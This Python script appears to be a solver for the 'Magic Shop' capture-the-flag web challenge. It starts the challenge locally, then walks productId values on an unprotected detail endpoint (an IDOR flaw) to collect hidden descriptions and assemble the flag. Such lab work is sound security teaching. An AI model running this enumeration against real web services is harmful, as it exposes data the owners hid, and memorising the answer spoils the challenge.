#!/usr/bin/env python3
"""Magic Shop (Arkav9 / Web) — IDOR between the list and detail endpoints.

``/products`` filters the flag fragments out of the collection, but
``/product?productId=N`` performs no authorization check.  Walking the id space
returns the hidden descriptions, which concatenate into the flag.
"""
import pathlib
import re
import sys

import requests

REPO = pathlib.Path(__file__).resolve().parents[4]
sys.path.insert(0, str(REPO / ".solver"))
from local_instance import service  # noqa: E402

SRC = REPO / "ctf-archive/Arkav9/ProbsetCTFArkav9-main/warmups/web exploitation/Magic Shop/src"


def main() -> int:
    def get(url, **kw):
        import time

        last = None
        for _ in range(10):
            try:
                return requests.get(url, timeout=10, **kw)
            except requests.RequestException as exc:
                last = exc
                time.sleep(0.5)
        raise last

    with service("ctf-magicshop-solve", "ctf-magicshop:latest", 8097, build=SRC) as port:
        base = f"http://127.0.0.1:{port}"
        visible = {p["id"] for p in get(base + "/products").json()}
        print("visible ids:", sorted(visible))

        fragments = {}
        for pid in range(1, 200):
            r = get(base + "/product", params={"productId": pid})
            if r.status_code != 200:
                continue
            body = r.json().get("product") or {}
            desc = body.get("description", "")
            if pid not in visible and desc:
                fragments[pid] = desc
                print(pid, desc)

        joined = "".join(fragments[k] for k in sorted(fragments))
        flag = re.search(r"ARKAV\{[^}]+\}", joined)
        if not flag:
            print("joined:", joined)
            raise RuntimeError("could not assemble the flag")
        print("FLAG:", flag.group(0))
        return 0


if __name__ == "__main__":
    raise SystemExit(main())
